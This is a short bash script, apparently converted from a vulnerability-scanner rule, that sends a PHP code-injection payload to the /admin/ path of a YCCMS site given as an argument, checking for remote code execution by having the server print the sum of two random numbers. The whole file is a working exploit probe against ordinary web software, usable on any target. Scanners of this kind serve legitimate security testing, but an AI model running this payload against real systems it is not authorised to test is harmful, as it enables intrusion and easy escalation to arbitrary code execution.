#!/bin/bash
# Converted from pocs\yccms-rce.yml

r=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/admin/?a=Factory();print($r%2b$r1);//../"
